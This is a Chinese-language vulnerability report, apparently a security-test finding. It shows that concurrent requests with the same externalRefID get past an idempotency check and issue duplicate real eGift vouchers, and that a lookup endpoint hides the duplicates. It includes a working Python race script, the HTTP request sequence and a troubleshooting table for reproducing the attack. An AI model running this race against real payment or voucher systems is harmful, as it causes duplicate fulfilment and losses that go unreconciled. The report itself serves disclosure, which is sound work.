# B2B direct-checkout：externalRefID 幂等在并发下失效 → 同一外部单号重复履约发券

## 一句话结论

`POST /v1/orders/b2b/direct-checkout` 的 `externalRefID` 幂等是 **check-then-act（非原子）**：
N 线程同刻投**逐字相同**的 externalRefID，会有多于一发同时通过存在性检查，产生**多个不同 orderID、
多张 eid 不同（tid 相同）的真 eGift 券**，各笔均真实扣款。串行重放同一 ref 才正确返回 409，
所以缺陷是 TOCTOU 竞态，不是幂等完全缺失。

放大因素：`GET .../externalref/{ref}` 读面在重复单存在时**只返回其中一条**，
下游按外部单号对账永远看不到多出来的那笔 ⇒ 重复履约/超额扣款不会被对账发现。

## 前置条件

1. 自持 B2B 主体（DP_ADMIN_WITH_STORE 即可，不需要超管）：
   - `email` / `password`（初始弱口令，本环境为预置测试账号，实测可登录）→ `POST /v1/users/b2b/login` 拿 Bearer
   - `dpID`（履约商 UUID，出现在 JWT 的 dpId claim 与所有钱包/订单路径里）
2. **同一个进程内「铸 secret → 立即使用」**：`POST /v1/users/b2b/{dpID}/api-secrets` 返回 44 字符明文，
   但该 client secret 成功下单后约 1 分钟内失效（长流程会拿到 401，是本条最常见的假阴性来源）。
3. 一个真实在售的 `productID` / `variantID` 与面额（本环境为 10 INR 数字券）。
4. 钱包余额充足（每成功一单扣一次面额）。
5. 直连目标主机（`python http.client` verify=False + trust_env=False，或 `curl --noproxy '*'`）；
   本机 mitmproxy 与该主机 TLS 握手失败，走代理会得到全阴性假结论。

## 调用契约（本环境实测）

```
x-client-id:     <dpID>
x-client-secret: <api-secrets 返回的明文>
Content-Type:    application/json
```

```json
{
  "dpID": "<dpID>",
  "productID": "PROD-<...>",
  "variantID": "VAR-<...>",
  "denomination": {"amount": 10, "currency": "INR"},
  "externalRefID": "<自造唯一串>"
}
```

## 复现步骤

### S0 取载体（同进程顺序执行，别跨步骤等）

```http
POST https://<HOST>/v1/users/b2b/login
Content-Type: application/json

{"email":"<DP_ADMIN_EMAIL>","password":"<REDACTED>"}
```
→ 200，JWT payload 含 `role=DP_ADMIN_WITH_STORE`、`dpId=<dpID>`。

```http
POST https://<HOST>/v1/users/b2b/<dpID>/api-secrets
Authorization: Bearer <token>
Content-Type: application/json

{"description":"zz-race-<rand>"}
```
→ 200 ~223B `{"secret":"<44 字符 base64 明文>","maskedSecret":"$2a$...","description":"...","createdAt":"..."}`

```http
GET https://<HOST>/v1/delivery-partners/<dpID>/wallet/balance
x-client-id: <dpID>
x-client-secret: <secret>
```
→ 200 `[{"walletID":"<uuid>","currency":"INR","balance":904694.8}]`  ← 记下基线余额

### S1 阴性对照：并发「丢更新」不成立（先关掉资金侧猜想）

`threading.Barrier` 让 **4 线程同刻**各投一单，**externalRefID 各不相同**：

- 4/4 全 200，orderID 互不相同，各 1 张券；
- `GET /v1/delivery-partners/{dpID}/wallet/transactions?limit=20` 逐笔核对：
  每单恰好 1 行 DEBIT，`balanceBefore/balanceAfter` 首尾相接、无重叠
  （若并发丢更新，会出现两单共享同一 balanceBefore）。

⇒ 「一价多卡 / 少扣」不成立，本条不是资金计算缺陷。

### S2 正判据：同一 externalRefID 并发 → 多张真券

`threading.Barrier` 让 **3 线程同刻**各投一单，body **除线程外逐字相同**，
`externalRefID` 取同一个自造串：

```python
import threading, http.client, json

barrier = threading.Barrier(3)
results = []

def fire():
    barrier.wait()                      # 必须真同刻，加锁排队就复现不了
    c = http.client.HTTPSConnection(HOST, 443, context=ssl._create_unverified_context())
    c.request("POST", "/v1/orders/b2b/direct-checkout", body=json.dumps(BODY),
              headers={"x-client-id": DPID, "x-client-secret": SECRET,
                       "Content-Type": "application/json"})
    r = c.getresponse(); results.append((r.status, r.read()))
```

实测输出：

| 线程 | 状态 | 结果 |
|---|---|---|
| 0 | 200 | `orderID=ORDIN...1a03922`，`status=COMPLETED`，`fulfillmentStatus=FULFILLED`，`vouchers[0].voucherPin=...&eid=<EID_1>&tid=<TID>` |
| 1 | 200 | `orderID=ORDIN...02b40ed`，同一 `externalRefID`，`vouchers[0].voucherPin=...&eid=<EID_2>&tid=<TID>` |
| 2 | 409 | 101B `{"error":"Resource conflict","errCode":"CONFLICT"}` |

判据：
- 两个 **不同 orderID** 对应 **同一个 externalRefID**；
- 两张券 **eid 不同、tid 相同**（同一券模板，不同实例）⇒ 是两张真券，不是同一张重放；
- 钱包按 **两笔各扣 10** 变化（904654.8→904644.8→904634.8），即平台确实出了两张券的钱。

**独立复现**：换一个全新 ref、改用 2 线程，可稳定再得 200×2（两个不同 orderID、各 1 券、各扣一次）。

### S3 串行对照：证明是 TOCTOU 而非幂等缺失

对**已存在**的 externalRefID 串行再投一次（非并发）：

```http
POST /v1/orders/b2b/direct-checkout
...
{"externalRefID":"<S2 用过的同一个 ref>"}
```
→ 409 101B `{"error":"Resource conflict","errCode":"CONFLICT"}`

判据：串行幂等有效，只有「多请求同时通过存在性检查」的窗口失效。
另可观察耗时：200 的两发耗时 6–7s，409 那发仅 1.7s 即被拒 ⇒ 判重发生在部分请求已提交之后。

### S4 服务端侧确认：订单库中确有两条

用平台侧（`dpId="*"` / `cpId="*"` 的超管 Bearer）读订单表：

```http
GET /v1/orders/b2b/delivery-partners/<dpID>?limit=30
Authorization: Bearer <SUPER_ADMIN token>
```
→ 200，`totalOrders=<n>`；命中 **2 条 externalRefID 完全相同**的订单，
均 `COMPLETED` / `FULFILLED`，各 `voucherCount=1`，券 eid 不同。

⇒ 重复履约已被服务端持久化为两条独立订单，不是响应层假象。

### S5 对账盲区（放大影响的关键）

```http
GET /v1/orders/b2b/delivery-partners/<dpID>/externalref/<S2 的 ref>
x-client-id: <dpID>
x-client-secret: <重新铸的 secret>
```
→ 200，~1212B，但**只返回其中一条 orderID**；另一条完全不可见。
随机 ref → 404 `RECORD_NOT_FOUND`。

⇒ 下游系统按外部单号对账时永远只看到一单，重复发卡在业务侧不可发现。

## 判据链（缺一不可）

1. 载体可用：同进程铸 secret → 立即成功下单，余额基线可读；
2. 阴性对照：并发**不同** ref 时 4/4 各成一单、逐笔 DEBIT 首尾相接（排除丢更新/少扣）；
3. 正判据：并发**相同** ref 时 ≥2 发 200 且 orderID 不同、券 eid 不同、各扣一次款；
4. 串行对照：同一 ref 串行重放稳定 409（排除「幂等根本没做」）；
5. 服务端侧：订单表里确有两条同 externalRefID 的 COMPLETED 订单；
6. 对账侧：`/externalref/{ref}` 只回一条（解释为什么没人发现）。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 全部 401 | client secret 过期 —— 必须「铸完立刻用」，下单成功后约 1 分钟即失效 |
| 并发全部 409 / 只成 1 单 | 线程没真同刻起跑（`threading.Barrier` 才是同刻；线程池排队不触发） |
| 并发不同 ref 也丢单 | 目标做了限流/排队，先把并发降回 2–3 并加 barrier 重试 |
| TLS 握手失败 / 000 | 走了本机 mitmproxy，必须 `trust_env=False` / `--noproxy '*'` |
| 403 逐字节同形 | 用了别人的 dpID；必须用自持主体 |
| 409 时 body 里 errCode 不同 | 目标版本变了，先复核 409 语义再下结论 |

## 影响边界（不超卖）

- 已证实：同一外部交易号在并发窗口被重复履约，产生多张真实可兑 eGift 券；平台侧确为多条独立订单；
  对外部单号的查询接口只暴露一条。
- 未证实：未支付、未调 redeem/consume/apply、未访问券的兑换域名，故不主张券已兑现。
- 资金侧特征：每张券都真实扣款，因此本轮不是「白拿」，而是「同一笔外部交易被重复出券」，
  对应平台超额备货/超额扣款；若外部渠道侧确认同一 ref 只可能有一笔支付，则多出的券即平台侧损失。
- 证伪条件：① 并发提到 8–16 线程仍恒为 1 个 orderID（其余全 409）⇒ 结论推翻；
  ② 外部渠道侧确认同一 externalRefID 可合法产生两笔独立支付 ⇒ 降级为「幂等语义与外部渠道不一致」；
  ③ `/externalref/{ref}` 能返回数组/两条 ⇒ 「对账盲区」部分推翻。